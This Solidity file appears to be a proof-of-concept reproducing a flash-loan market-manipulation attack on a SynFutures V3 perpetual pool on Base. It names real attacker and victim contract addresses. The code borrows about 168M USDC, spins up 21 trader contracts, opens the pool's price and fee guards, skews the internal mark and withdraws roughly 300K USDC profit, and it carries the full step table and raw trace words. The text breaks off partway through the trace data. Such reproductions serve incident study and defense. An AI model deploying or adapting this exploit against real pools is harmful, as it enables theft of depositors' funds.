// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.19;

import "../basetest.sol";

// @KeyInfo - Total Lost : ~306K USDC drained from the SynFutures V3 pool (attacker net ~301K USDC; ~5K left in the Gate)
// Attacker : https://basescan.org/address/0x1cFf623a8828038E7A57Da40F07429705231d52d
// Attack Contract : https://basescan.org/address/0x14D5f0ceD0bC40265EdA6e2b5153bB6e34402798
// Vulnerable Contract : https://basescan.org/address/0x04d72Fb4803b4E02F14971e5bD092375Eb330749 (SynFutures V3 pool proxy, impl 0xc4f8...5272 UNVERIFIED)
// Attack Tx : https://basescan.org/tx/0x1a29b79b716a692d4fd9758a6f01dc88395ad95059f4ea2d27f643c6f645f894

// @Info
// SynFutures V3 (Oyster AMM) flash-loan internal-mark manipulation on Base, 2026-12-21. One of the
// two transactions of the incident; this one drains 306,352.969709 USDC and nets 301,349.568568 USDC.
//
// Mechanism (decoded, not replayed - see the round-trip check in the test):
// every trade() in the attack disables both of the pool's execution guards. The price-limit tick is
// set to +/-300000 (the extreme tick, i.e. no price bound) and the 16-bit stability-fee-ratio guard
// is set to 0xffff (max, i.e. no fee bound). With both guards open the attacker flash-borrows ~168.38M
// USDC, seeds liquidity, then pushes the pool's OWN internal AMM mark with large longs at tick +300000
// and unwinds with the mirror shorts at tick -300000. Against that skewed mark each of 18 identical
// accounts opens and closes the same 236.957437e18 base position and settles out at ~46,190 USDC on a
// 25,000 USDC margin. The pool settles perpetual positions against its own internal mark with no TWAP
// and no bound, which is the same failure family as reading a live spot oracle; a burst of self-funded
// trades moves the mark and the settlement pays out on the moved mark.
//
// Apparent, implementation unverified: the pool implementation is not verified on Basescan, so the
// exact faulty line cannot be cited and the design is read from the trace plus the public Oyster AMM
// SDK layouts. SynFutures publicly described the incident as market manipulation with no smart-contract
// vulnerability; this PoC does not assert a specific code line, it reproduces the on-chain effect.

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

// Morpho Blue (Base): 0xBBBBBbbBBb9cC5e90e3b3Af64bdAF62C37EEFFCb
interface IMorpho {
    function flashLoan(address token, uint256 assets, bytes calldata data) external;
}

// SynFutures V3 Oyster AMM Instrument. Args are packed bytes32[2] words; the layouts below are the
// public ones from github.com/SynFutures/oyster-sdk (src/common/util.ts).
interface IInstrument {
    function trade(bytes32[2] calldata args) external;
    function add(bytes32[2] calldata args) external;
    function place(bytes32[2] calldata args) external;
    function inquire(uint32 expiry, int256 size) external view;
}

// SynFutures V3 Gate: custodies margin. deposit/withdraw pack (quantity << 160 | token) into one word.
interface IGate {
    function deposit(bytes32 arg) external;
    function withdraw(bytes32 arg) external;
}

contract Trader {
    address internal immutable boss;

    constructor() {
        boss = msg.sender;
    }

    modifier onlyBoss() {
        require(msg.sender == boss, "not boss");
        _;
    }

    function approveMax(IERC20 token, address spender) external onlyBoss {
        token.approve(spender, type(uint256).max);
    }

    function deposit(IGate gate, bytes32 w) external onlyBoss {
        gate.deposit(w);
    }

    function withdraw(IGate gate, bytes32 w) external onlyBoss {
        gate.withdraw(w);
    }

    function trade(IInstrument pool, bytes32[2] calldata a) external onlyBoss {
        pool.trade(a);
    }

    function add(IInstrument pool, bytes32[2] calldata a) external onlyBoss {
        pool.add(a);
    }

    function place(IInstrument pool, bytes32[2] calldata a) external onlyBoss {
        pool.place(a);
    }

    function sweep(IERC20 token) external onlyBoss {
        token.transfer(boss, token.balanceOf(address(this)));
    }
}

contract SynFuturesAttack {
    uint256 constant NH = 21;
    uint256 constant NSTEP = 89;

    IERC20 constant USDC = IERC20(0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913);
    IMorpho constant MORPHO = IMorpho(0xBBBBBbbBBb9cC5e90e3b3Af64bdAF62C37EEFFCb);
    IInstrument constant POOL = IInstrument(0x04d72Fb4803b4E02F14971e5bD092375Eb330749);
    IGate constant GATE = IGate(0x208B443983D8BcC8578e9D86Db23FbA547071270);

    uint256 constant FLASH = 168_377_478_000000; // 168,377,478 USDC, Morpho fee 0
    uint256 constant MASK128 = (1 << 128) - 1;

    // Named fields shared by every trade/add/place in this attack (recovered from the trace).
    uint32 constant EXPIRY = type(uint32).max; // 0xffffffff = the PERP (perpetual) instrument
    uint32 constant DEADLINE = 1_797_875_163; // unix deadline packed in every word
    // Observed on-chain in bits [88,104) of every trade page0, value 0xffff. Placement is forced by
    // the SDK field arithmetic (expiry 32 + tick 24 + deadline 32 = 88, then ratioLength = 16). The
    // oyster-sdk main branch neither encodes nor decodes this field, so the deployed Base contract is
    // a newer build; the semantic name (the trade stability-fee-ratio guard) is INFERRED, not SDK
    // proven. 0xffff is the max value = the guard is fully open. place() carries 0 in the same bits.
    uint16 constant TRADE_RATIO_GUARD = 0xffff;

    // op: 0 deposit, 1 withdraw, 2 trade, 3 add, 4 place. For deposit/withdraw, amount = token quantity.
    struct St {
        uint8 h; // trader-account index
        uint8 op;
        int256 tick; // trade/place limit tick
        int256 size; // trade/place signed position size (int128)
        uint256 amount; // trade/place/add quote amount (1e18) or gate quantity (token native)
        uint48 limitTicks; // add: packed (minTickLower<<24 | maxTickUpper)
        int256 tdu; // add: tickDeltaUpper
        int256 tdl; // add: tickDeltaLower
    }

    Trader[NH] internal traders;

    // ---- public Oyster AMM pack helpers (mirror github.com/SynFutures/oyster-sdk util.ts) ----

    // encodeParamForTradeAndPlace: page0 = expiry[0:32] | tick(int24)[32:56] | deadline[56:88],
    // page1 = amount(int128)[0:128] | size(int128)[128:256]. The ratioGuard at [88:104] is the one
    // observed field beyond oyster-sdk main (see TRADE_RATIO_GUARD); place passes 0 there.
    function packTradeOrPlace(uint32 expiry, int24 tick, uint32 deadline, uint16 ratioGuard, uint256 amount, int256 size)
        internal
        pure
        returns (bytes32 w0, bytes32 w1)
    {
        uint256 p0 = (uint256(ratioGuard) << 88) | (uint256(deadline) << 56) | (uint256(uint24(tick)) << 32)
            | uint256(expiry);
        uint256 p1 = (uint256(uint128(int128(size))) << 128) | (amount & MASK128);
        w0 = bytes32(p0);
        w1 = bytes32(p1);
    }

    // encodeAddParam: page0 = expiry[0:32] | limitTicks(uint48)[32:80] | deadline[80:112],
    // page1 = amount(uint128)[0:128] | tickDeltaUpper(uint24)[128:152] | tickDeltaLower(uint24)[152:176].
    function packAdd(uint32 expiry, uint48 limitTicks, uint32 deadline, uint256 amount, int24 tdu, int24 tdl)
        internal
        pure
        returns (bytes32 w0, bytes32 w1)
    {
        uint256 p0 = (uint256(deadline) << 80) | (uint256(limitTicks) << 32) | uint256(expiry);
        uint256 p1 = (uint256(uint24(tdl)) << 152) | (uint256(uint24(tdu)) << 128) | (amount & MASK128);
        w0 = bytes32(p0);
        w1 = bytes32(p1);
    }

    // encodeParamForDepositAndWithdraw: quantity(uint96)[160:256] | token(address)[0:160].
    function packGate(address token, uint256 quantity) internal pure returns (bytes32) {
        return bytes32((quantity << 160) | uint256(uint160(token)));
    }

    // Build the bytes32[2] for one step from its named fields.
    function buildWord(St memory s) internal pure returns (bytes32 w0, bytes32 w1) {
        if (s.op == 0 || s.op == 1) {
            w0 = packGate(address(USDC), s.amount);
            w1 = bytes32(0);
        } else if (s.op == 3) {
            (w0, w1) = packAdd(EXPIRY, s.limitTicks, DEADLINE, s.amount, int24(s.tdu), int24(s.tdl));
        } else {
            uint16 guard = s.op == 2 ? TRADE_RATIO_GUARD : 0; // trade opens the guard, place leaves it 0
            (w0, w1) = packTradeOrPlace(EXPIRY, int24(s.tick), DEADLINE, guard, s.amount, s.size);
        }
    }

    // Reconstructed words, built from the named fields above (for the in-test round-trip check).
    function packedWords() public pure returns (bytes32[2][NSTEP] memory w) {
        St[NSTEP] memory s = _steps();
        for (uint256 i = 0; i < NSTEP; i++) {
            (w[i][0], w[i][1]) = buildWord(s[i]);
        }
    }

    function run() external {
        MORPHO.flashLoan(address(USDC), FLASH, "");
        USDC.transfer(msg.sender, USDC.balanceOf(address(this)));
    }

    function onMorphoFlashLoan(uint256 assets, bytes calldata) external {
        require(msg.sender == address(MORPHO), "not morpho");

        uint256[NH] memory f = _fund();
        for (uint256 i = 0; i < NH; i++) {
            Trader t = new Trader();
            traders[i] = t;
            USDC.transfer(address(t), f[i]);
            t.approveMax(USDC, address(GATE));
        }

        St[NSTEP] memory s = _steps();
        for (uint256 i = 0; i < NSTEP; i++) {
            Trader t = traders[s[i].h];
            (bytes32 w0, bytes32 w1) = buildWord(s[i]);
            uint8 o = s[i].op;
            if (o == 0) t.deposit(GATE, w0);
            else if (o == 1) t.withdraw(GATE, w0);
            else if (o == 2) t.trade(POOL, [w0, w1]);
            else if (o == 3) t.add(POOL, [w0, w1]);
            else t.place(POOL, [w0, w1]);
        }

        for (uint256 i = 0; i < NH; i++) {
            traders[i].sweep(USDC);
        }

        USDC.approve(address(MORPHO), assets); // repay (fee 0)
    }

    function _fund() internal pure returns (uint256[NH] memory f) {
        f[0] = 35000000000;
        f[1] = 92535437000000;
        f[2] = 69782671362931;
        f[3] = 25000000000;
        f[4] = 25000000000;
        f[5] = 25000000000;
        f[6] = 25000000000;
        f[7] = 25000000000;
        f[8] = 25000000000;
        f[9] = 25000000000;
        f[10] = 25000000000;
        f[11] = 25000000000;
        f[12] = 25000000000;
        f[13] = 25000000000;
        f[14] = 25000000000;
        f[15] = 25000000000;
        f[16] = 25000000000;
        f[17] = 25000000000;
        f[18] = 25000000000;
        f[19] = 25000000000;
        f[20] = 25000000000;
    }
    function _steps() internal pure returns (St[NSTEP] memory s) {
        s[0]=St(0,0,0,0,35000000000,0,0,0); // deposit
        s[1]=St(1,0,0,0,92535437000000,0,0,0); // deposit
        s[2]=St(2,0,0,0,24315168000000,0,0,0); // deposit
        s[3]=St(3,0,0,0,25000000000,0,0,0); // deposit
        s[4]=St(4,0,0,0,25000000000,0,0,0); // deposit
        s[5]=St(5,0,0,0,25000000000,0,0,0); // deposit
        s[6]=St(6,0,0,0,25000000000,0,0,0); // deposit
        s[7]=St(7,0,0,0,25000000000,0,0,0); // deposit
        s[8]=St(8,0,0,0,25000000000,0,0,0); // deposit
        s[9]=St(9,0,0,0,25000000000,0,0,0); // deposit
        s[10]=St(10,0,0,0,25000000000,0,0,0); // deposit
        s[11]=St(11,0,0,0,25000000000,0,0,0); // deposit
        s[12]=St(12,0,0,0,25000000000,0,0,0); // deposit
        s[13]=St(13,0,0,0,25000000000,0,0,0); // deposit
        s[14]=St(14,0,0,0,25000000000,0,0,0); // deposit
        s[15]=St(15,0,0,0,25000000000,0,0,0); // deposit
        s[16]=St(16,0,0,0,25000000000,0,0,0); // deposit
        s[17]=St(17,0,0,0,25000000000,0,0,0); // deposit
        s[18]=St(18,0,0,0,25000000000,0,0,0); // deposit
        s[19]=St(19,0,0,0,25000000000,0,0,0); // deposit
        s[20]=St(20,0,0,0,25000000000,0,0,0); // deposit
        s[21]=St(0,2,-300000,-771611674630655733,35000000000000000000000,0,0,0); // trade
        s[22]=St(0,2,-300000,-785180111083788623,0,0,0,0); // trade
        s[23]=St(0,2,-300000,-450389077437529798,0,0,0,0); // trade
        s[24]=St(0,2,-300000,-228024639717234116,0,0,0,0); // trade
        s[25]=St(1,3,0,0,64218838000000000000000000,276441812210656,295,295); // add
        s[26]=St(1,2,300000,531368787149221883482946,28316599000000000000000000,0,0,0); // trade
        s[27]=St(2,2,300000,456280832721004417401820,24315168000000000000000000,0,0,0); // trade
        s[28]=St(3,2,300000,236957437282647221597,25000000000000000000000,0,0,0); // trade
        s[29]=St(4,2,300000,236957437282647221597,25000000000000000000000,0,0,0); // trade
        s[30]=St(5,2,300000,236957437282647221597,25000000000000000000000,0,0,0); // trade
        s[31]=St(6,2,300000,236957437282647221597,25000000000000000000000,0,0,0); // trade
        s[32]=St(7,2,300000,236957437282647221597,25000000000000000000000,0,0,0); // trade
        s[33]=St(8,2,300000,236957437282647221597,25000000000000000000000,0,0,0); // trade
        s[34]=St(9,2,300000,236957437282647221597,25000000000000000000000,0,0,0); // trade
        s[35]=St(10,2,300000,236957437282647221597,25000000000000000000000,0,0,0); // trade
        s[36]=St(11,2,300000,236957437282647221597,25000000000000000000000,0,0,0); // trade
        s[37]=St(12,2,300000,236957437282647221597,25000000000000000000000,0,0,0); // trade
        s[38]=St(13,2,300000,236957437282647221597,25000000000000000000000,0,0,0); // trade
        s[39]=St(14,2,300000,236957437282647221597,25000000000000000000000,0,0,0); // trade
        s[40]=St(15,2,300000,236957437282647221597,25000000000000000000000,0,0,0); // trade
        s[41]=St(16,2,300000,236957437282647221597,25000000000000000000000,0,0,0); // trade
        s[42]=St(17,2,300000,236957437282647221597,25000000000000000000000,0,0,0); // trade
        s[43]=St(18,2,300000,236957437282647221597,25000000000000000000000,0,0,0); // trade
        s[44]=St(19,2,300000,236957437282647221597,25000000000000000000000,0,0,0); // trade
        s[45]=St(20,2,300000,236957437282647221608,25000000000000000000000,0,0,0); // trade
        s[46]=St(0,2,73319,2013981604638900555,0,0,0,0); // trade
        s[47]=St(2,0,0,0,45467503362931,0,0,0); // deposit
        s[48]=St(2,4,73305,991914853741313950873523,45467503362931000000000000,0,0,0); // place
        s[49]=St(1,2,-300000,-531368787149221883482946,0,0,0,0); // trade
        s[50]=St(2,2,-300000,-456280832721004417401820,0,0,0,0); // trade
        s[51]=St(3,2,-300000,-236957437282647221597,0,0,0,0); // trade
        s[52]=St(4,2,-300000,-236957437282647221597,0,0,0,0); // trade
        s[53]=St(5,2,-300000,-236957437282647221597,0,0,0,0); // trade
        s[54]=St(6,2,-300000,-236957437282647221597,0,0,0,0); // trade
        s[55]=St(7,2,-300000,-236957437282647221597,0,0,0,0); // trade
        s[56]=St(8,2,-300000,-236957437282647221597,0,0,0,0); // trade
        s[57]=St(9,2,-300000,-236957437282647221597,0,0,0,0); // trade
        s[58]=St(10,2,-300000,-236957437282647221597,0,0,0,0); // trade
        s[59]=St(11,2,-300000,-236957437282647221597,0,0,0,0); // trade
        s[60]=St(12,2,-300000,-236957437282647221597,0,0,0,0); // trade
        s[61]=St(13,2,-300000,-236957437282647221597,0,0,0,0); // trade
        s[62]=St(14,2,-300000,-236957437282647221597,0,0,0,0); // trade
        s[63]=St(15,2,-300000,-236957437282647221597,0,0,0,0); // trade
        s[64]=St(16,2,-300000,-236957437282647221597,0,0,0,0); // trade
        s[65]=St(17,2,-300000,-236957437282647221597,0,0,0,0); // trade
        s[66]=St(18,2,-300000,-236957437282647221597,0,0,0,0); // trade
        s[67]=St(19,2,-300000,-236957437282647221597,0,0,0,0); // trade
        s[68]=St(20,2,-300000,-236957437282647221608,0,0,0,0); // trade
        s[69]=St(1,1,0,0,92560436000000,0,0,0); // withdraw
        s[70]=St(2,1,0,0,69712900084817,0,0,0); // withdraw
        s[71]=St(3,1,0,0,46194599675,0,0,0); // withdraw
        s[72]=St(4,1,0,0,46192109968,0,0,0); // withdraw
        s[73]=St(5,1,0,0,46189620234,0,0,0); // withdraw
        s[74]=St(6,1,0,0,46187130472,0,0,0); // withdraw
        s[75]=St(7,1,0,0,46184640683,0,0,0); // withdraw
        s[76]=St(8,1,0,0,46182150867,0,0,0); // withdraw
        s[77]=St(9,1,0,0,46179661023,0,0,0); // withdraw
        s[78]=St(10,1,0,0,46177171152,0,0,0); // withdraw
        s[79]=St(11,1,0,0,46174681254,0,0,0); // withdraw
        s[80]=St(12,1,0,0,46172191328,0,0,0); // withdraw
        s[81]=St(13,1,0,0,46169701375,0,0,0); // withdraw
        s[82]=St(14,1,0,0,46167211395,0,0,0); // withdraw
        s[83]=St(15,1,0,0,46164721388,0,0,0); // withdraw
        s[84]=St(16,1,0,0,46162231353,0,0,0); // withdraw
        s[85]=St(17,1,0,0,46159741290,0,0,0); // withdraw
        s[86]=St(18,1,0,0,46157251201,0,0,0); // withdraw
        s[87]=St(19,1,0,0,46154761084,0,0,0); // withdraw
        s[88]=St(20,1,0,0,46152270940,0,0,0); // withdraw
    }

    // Ground-truth words lifted verbatim from the attack transaction trace.
    function traceWords() public pure returns (bytes32[2][NSTEP] memory o) {
        o[0][0]=0x000000000000000826299e00833589fcd6edb6e08f4c7c32d4f71b54bda02913; o[0][1]=0x0000000000000000000000000000000000000000000000000000000000000000;
        o[1][0]=0x000000000000542915d9fd40833589fcd6edb6e08f4c7c32d4f71b54bda02913; o[1][1]=0x0000000000000000000000000000000000000000000000000000000000000000;
        o[2][0]=0x000000000000161d50f38800833589fcd6edb6e08f4c7c32d4f71b54bda02913; o[2][1]=0x0000000000000000000000000000000000000000000000000000000000000000;
        o[3][0]=0x0000000000000005d21dba00833589fcd6edb6e08f4c7c32d4f71b54bda02913; o[3][1]=0x0000000000000000000000000000000000000000000000000000000000000000;
        o[4][0]=0x0000000000000005d21dba00833589fcd6edb6e08f4c7c32d4f71b54bda02913; o[4][1]=0x0000000000000000000000000000000000000000000000000000000000000000;
        o[5][0]=0x0000000000000005d21dba00833589fcd6edb6e08f4c7c32d4f71b54bda02913; o[5][1]=0x0000000000000000000000000000000000000000000000000000000000000000;
        o[6][0]=0x0000000000000005d21dba00833589fcd6edb6e08f4c7c32d4f71b54bda02913; o[6][1]=0x0000000000000000000000000000000000000000000000000000000000000000;
        o[7][0]=0x0000000000000005d21dba00833589fcd6edb6e08f4c7c32d4f71b54bda02913; o[7][1]=0x0000000000000000000000000000000000000000000000000000000000000000;
        o[8][0]=0x0000000000000005d21dba00833589fcd6edb6e08f4c7c32d4f71b54bda02913; o[8][1]=0x0000000000000000000000000000000000000000000000000000000000000000;
        o[9][0]=0x0000000000000005d21dba00833589fcd6edb6e08f4c7c32d4f71b54bda02913; o[9][1]=0x0000000000000000000000000000000000000000000000000000000000000000;
        o[10][0]=0x0000000000000005d21dba00833589fcd6edb6e08f4c7c32d4f71b54bda02913; o[10][1]=0x0000000000000000000000000000000000000000000000000000000000000000;
        o[11][0]=0x0000000000000005d21dba00833589fcd6edb6e08f4c7c32d4f71b54bda02913; o[11][1]=0x0000000000000000000000000000000000000000000000000000000000000000;
        o[12][0]=0x0000000000000005d21dba00833589fcd6edb6e08f4c7c32d4f71b54bda02913; o[12][1]=0x0000000000000000000000000000000000000000000000000000000000000000;
        o[13][0]=0x0000000000000005d21dba00833589fcd6edb6e08f4c7c32d4f71b54bda02913; o[13][1]=0x0000000000000000000000000000000000000000000000000000000000000000;
        o[14][0]=0x0000000000000005d21dba00833589fcd6edb6e08f4c7c32d4f71b54bda02913; o[14][1]=0x0000000000000000000000000000000000000000000000000000000000000000;
        o[15][0]=0x0000000000000005d21dba00833589fcd6edb6e08f4c7c32d4f71b54bda02913; o[15][1]=0x0000000000000000000000000000000000000000000000000000000000000000;
        o[16][0]=0x0000000000000005d21dba00833589fcd6edb6e08f4c7c32d4f71b54bda02913; o[16][1]=0x0000000000000000000000000000000000000000000000000000000000000000;
        o[17][0]=0x0000000000000005d21dba00833589fcd6edb6e08f4c7c32d4f71b54bda02913; o[17][1]=0x0000000000000000000000000000000000000000000000000000000000000000;
        o[18][0]=0x0000000000000005d21dba00833589fcd6edb6e08f4c7c32d4f71b54bda02913; o[18][1]=0x0000000000000000000000000000000000000000000000000000000000000000;
        o[19][0]=0x0000000000000005d21dba00833589fcd6edb6e08f4c7c32d4f71b54bda02913; o[19][1]=0x0000000000000000000000000000000000000000000000000000000000000000;
        o[20][0]=0x0000000000000005d21dba00833589fcd6edb6e08f4c7c32d4f71b54bda02913; o[20][1]=0x0000000000000000000000000000000000000000000000000000000000000000;
        o[21][0]=0x00000000000000000000000000000000000000ffff6b2965dbfb6c20ffffffff; o[21][1]=0xfffffffffffffffff54aaf452518710b00000000000007695a92c20d6fe00000;
        o[22][0]=0x00000000000000000000000000000000000000ffff6b2965dbfb6c20ffffffff; o[22][1]=0xfffffffffffffffff51a7ad95a2626b100000000000000000000000000000000;
        o[23][0]=0x00000000000000000000000000000000000000ffff6b2965dbfb6c20ffffffff; o[23][1]=0xfffffffffffffffff9bfe585349ec13a00000000000000000000000000000000;
        o[24][0]=0x00000000000000000000000000000000000000ffff6b2965dbfb6c20ffffffff; o[24][1]=0xfffffffffffffffffcd5e4cc5d9e2a3c00000000000000000000000000000000;
        o[25][0]=0x0000000000000000000000000000000000006b2965dbfb6c200493e0ffffffff; o[25][1]=0x000000000000000000000001270001270000000000351ede2f0745fdc5980000;
        o[26][0]=0x00000000000000000000000000000000000000ffff6b2965db0493e0ffffffff; o[26][1]=0x00000000000070858f4697b9613713420000000000176c45e85c6899147c0000;
        o[27][0]=0x00000000000000000000000000000000000000ffff6b2965db0493e0ffffffff; o[27][1]=0x000000000000609f0893c84b13ae43dc0000000000141cefe603eea5e0800000;
        o[28][0]=0x00000000000000000000000000000000000000ffff6b2965db0493e0ffffffff; o[28][1]=0x000000000000000cd871edc11717255d000000000000054b40b1f852bda00000;
        o[29][0]=0x00000000000000000000000000000000000000ffff6b2965db0493e0ffffffff; o[29][1]=0x000000000000000cd871edc11717255d000000000000054b40b1f852bda00000;
        o[30][0]=0x00000000000000000000000000000000000000ffff6b2965db0493e0ffffffff; o[30][1]=0x000000000000000cd871edc11717255d000000000000054b40b1f852bda00000;
        o[31][0]=0x00000000000000000000000000000000000000ffff6b2965db0493e0ffffffff; o[31][1]=0x000000000000000cd871edc11717255d000000000000054b40b1f852bda00000;
        o[32][0]=0x00000000000000000000000000000000000000ffff6b2965db0493e0ffffffff; o[32][1]=0x000000000000000cd871edc11717255d000000000000054b40b1f852bda00000;
        o[33][0]=0x00000000000000000000000000000000000000ffff6b2965db0493e0ffffffff; o[33][1]=0x000000000000000cd871edc11717255d000000000000054b40b1f852bda00000;
        o[34][0]=0x00000000000000000000000000000000000000ffff6b2965db0493e0ffffffff; o[34][1]=0x000000000000000cd871edc11717255d000000000000054b40b1f852bda00000;
        o[35][0]=0x00000000000000000000000000000000000000ffff6b2965db0493e0ffffffff; o[35][1]=0x000000000000000cd871edc11717255d000000000000054b40b1f852bda00000;
        o[36][0]=0x00000000000000000000000000000000000000ffff6b2965db0493e0ffffffff; o[36][1]=0x000000000000000cd871edc11717255d000000000000054b40b1f852bda00000;
        o[37][0]=0x00000000000000000000000000000000000000ffff6b2965db0493e0ffffffff; o[37][1]=0x000000000000000cd871edc11717255d000000000000054b40b1f852bda00000;
        o[38][0]=0x00000000000000000000000000000000000000ffff6b2965db0493e0ffffffff; o[38][1]=0x000000000000000cd871edc11717255d000000000000054b40b1f852bda00000;
        o[39][0]=0x00000000000000000000000000000000000000ffff6b2965db0493e0ffffffff; o[39][1]=0x000000000000000cd871edc11717255d000000000000054b40b1f852bda00000;
        o[40][0]=0x00000000000000000000000000000000000000ffff6b2965db0493e0ffffffff; o[40][1]=0x000000000000000cd871edc11717255d000000000000054b40b1f852bda00000;
        o[41][0]=0x00000000000000000000000000000000000000ffff6b2965db0493e0ffffffff; o[41][1]=0x000000000000000cd871edc11717255d000000000000054b40b1f852bda00000;
        o[42][0]=0x00000000000000000000000000000000000000ffff6b2965db0493e0ffffffff; o[42][1]=0x000000000000000cd871edc11717255d000000000000054b40b1f852bda00000;
        o[43][0]=0x00000000000000000000000000000000000000ffff6b2965db0493e0ffffffff; o[43][1]=0x000000000000000cd871edc11717255d000000000000054b40b1f852bda00000;
        o[44][0]=0x00000000000000000000000000000000000000ffff6b2965db0493e0ffffffff; o[44][1]=0x000000000000000cd871edc11717255d000000000000054b40b1f852bda00000;
        o[45][0]=0x00000000000000000000000000000000000000ffff6b2965db0493e0ffffffff; o[45][1]=0x000000000000000cd871edc117172568000000000000054b40b1f852bda00000;
        o[46][0]=0x00000000000000000000000000000000000000ffff6b2965db011e67ffffffff; o[46][1]=0x00000000000000001bf3199950ac414b00000000000000000000000000000000;
        o[47][0]=0x000000000000295a3a630373833589fcd6edb6e08f4c7c32d4f71b54bda02913; o[47][1]=0x0000000000000000000000000000000000000000000000000000000000000000;
        o[48][0]=0x0000000000000000000000000000000000000000006b2965db011e59ffffffff; o[48][1]=0x000000000000d20bcfdd17981485f7b30000000000259c1e4bd2648aa5563000;
        o[49][0]=0x00000000000000000000000000000000000000ffff6b2965dbfb6c20ffffffff; o[49][1]=0xffffffffffff8f7a70b968469ec8ecbe00000000000000000000000000000000;
        o[50][0]=0x00000000000000000000000000000000000000ffff6b2965dbfb6c20ffffffff; o[50][1]=0xffffffffffff9f60f76c37b4ec51bc2400000000000000000000000000000000;
        o[51][0]=0x00000000000000000000000000000000000000ffff6b2965dbfb6c20ffffffff; o[51][1]=0xfffffffffffffff3278e123ee8e8daa300000000000000000000000000000000;
        o[52][0]=0x00000000000000000000000000000000000000ffff6b2965dbfb6c20ffffffff; o[52][1]=0xfffffffffffffff3278e123ee8e8daa300000000000000000000000000000000;
        o[53][0]=0x00000000000000000000000000000000000000ffff6b2965dbfb6c20ffffffff; o[53][1]=0xfffffffffffffff3278e123ee8e8daa300000000000000000000000000000000;
        o[54][0]=0x00000000000000000000000000000000000000ffff6b2965dbfb6c20ffffffff; o[54][1]=0xfffffffffffffff3278e123ee8e8daa300000000000000000000000000000000;
        o[55][0]=0x00000000000000000000000000000000000000ffff6b2965dbfb6c20ffffffff; o[55][1]=0xfffffffffffffff3278e123ee8e8daa300000000000000000000000000000000;
        o[56][0]=0x00000000000000000000000000000000000000ffff6b2965dbfb6c20ffffffff; o[56][1]=0xfffffffffffffff3278e123ee8e8daa300000000000000000000000000000000;
        o[57][0]=0x00000000000000000000000000000000000000ffff6b2965dbfb6c20ffffffff; o[57][1]=0xfffffffffffffff3278e123ee8e8daa300000000000000000000000000000000;
        o[58][0]=0x00000000000000000000000000000000000000ffff6b2965dbfb6c20ffffffff; o[58][1]=0xfffffffffffffff3278e123ee8e8daa300000000000000000000000000000000;
        o[59][0]=0x00000000000000000000000000000000000000ffff6b2965dbfb6c20ffffffff; o[59][1]=0xfffffffffffffff3278e123ee8e8daa300000000000000000000000000000000;
        o[60][0]=0x00000000000000000000000000000000000000ffff6b2965dbfb6c20ffffffff; o[60][1]=0xfffffffffffffff3278e123ee8e8daa300000000000000000000000000000000;
        o[61][0]=0x00000000000000000000000000000000000000ffff6b2965dbfb6c20ffffffff; o[61][1]=0xfffffffffffffff3278e123ee8e8daa300000000000000000000000000000000;
        o[62][0]=0x00000000000000000000000000000000000000ffff6b2965dbfb6c20ffffffff; o[62][1]=0xfffffffffffffff3278e123ee8e8daa300000000000000000000000000000000;
        o[63][0]=0x00000000000000000000000000000000000000ffff6b2965dbfb6c20ffffffff; o[63][1]=0xfffffffffffffff3278e123ee8e8daa300000000000000000000000000000000;
        o[64][0]=0x00000000000000000000000000000000000000ffff6b2965dbfb6c20ffffffff; o[64][1]=0xfffffffffffffff3278e123ee8e8daa300000000000000000000000000000000;
        o[65][0]=0x00000000000000000000000000000000000000ffff6b2965dbfb6c20ffffffff; o[65][1]=0xfffffffffffffff3278e123ee8e8daa300000000000000000000000000000000;
        o[66][0]=0x00000000000000000000000000000000000000ffff6b2965dbfb6c20ffffffff; o[66][1]=0xfffffffffffffff3278e123ee8e8daa300000000000000000000000000000000;
        o[67][0]=0x00000000000000000000000000000000000000ffff6b2965dbfb6c20ffffffff; o[67][1]=0xfffffffffffffff3278e123ee8e8daa300000000000000000000000000000000;
        o[68][0]=0x00000000000000000000000000000000000000ffff6b2965dbfb6c20ffffffff; o[68][1]=0xfffffffffffffff3278e123ee8e8da9800000000000000000000000000000000;
        o[69][0]=0x000000000000542ee7e87500833589fcd6edb6e08f4c7c32d4f71b54bda02913; o[69][1]=0x0000000000000000000000000000000000000000000000000000000000000000;
        o[70][0]=0x0000000000003f674ca55451833589fcd6edb6e08f4c7c32d4f71b54bda02913; o[70][1]=0x0000000000000000000000000000000000000000000000000000000000000000;
        o[71][0]=0x000000000000000ac169a6fb833589fcd6edb6e08f4c7c32d4f71b54bda02913; o[71][1]=0x0000000000000000000000000000000000000000000000000000000000000000;
        o[72][0]=0x000000000000000ac143a990833589fcd6edb6e08f4c7c32d4f71b54bda02913; o[72][1]=0x0000000000000000000000000000000000000000000000000000000000000000;
        o[73][0]=0x000000000000000ac11dac0a833589fcd6edb6e08f4c7c32d4f71b54bda02913; o[73][1]=0x0000000000000000000000000000000000000000000000000000000000000000;
        o[74][0]=0x000000000000000ac0f7ae68833589fcd6edb6e08f4c7c32d4f71b54bda02913; o[74][1]=0x0000000000000000000000000000000000000000000000000000000000000000;
        o[75][0]=0x000000000000000ac0d1b0ab833589fcd6edb6e08f4c7c32d4f71b54bda02913; o[75][1]=0x0000000000000000000000000000000000000000000000000000000000000000;
        o[76][0]=0x000000000000000ac0abb2d3833589fcd6edb6e08f4c7c32d4f71b54bda02913; o[76][1]=0x0000000000000000000000000000000000000000000000000000000000000000;
        o[77][0]=0x000000000000000ac085b4df833589fcd6edb6e08f4c7c32d4f71b54bda02913; o[77][1]=0x0000000000000000000000000000000000000000000000000000000000000000;
        o[78][0]=0x000000000000000ac05fb6d0833589fcd6edb6e08f4c7c32d4f71b54bda02913; o[78][1]=0x0000000000000000000000000000000000000000000000000000000000000000;
        o[79][0]=0x000000000000000ac039b8a6833589fcd6edb6e08f4c7c32d4f71b54bda02913; o[79][1]=0x0000000000000000000000000000000000000000000000000000000000000000;
        o[80][0]=0x000000000000000ac013ba60833589fcd6edb6e08f4c7c32d4f71b54bda02913; o[80][1]=0x0000000000000000000000000000000000000000000000000000000000000000;
        o[81][0]=0x000000000000000abfedbbff833589fcd6edb6e08f4c7c32d4f71b54bda02913; o[81][1]=0x0000000000000000000000000000000000000000000000000000000000000000;
        o[82][0]=0x000000000000000abfc7bd83833589fcd6edb6e08f4c7c32d4f71b54bda02913; o[82][1]=0x0000000000000000000000000000000000000000000000000000000000000000;
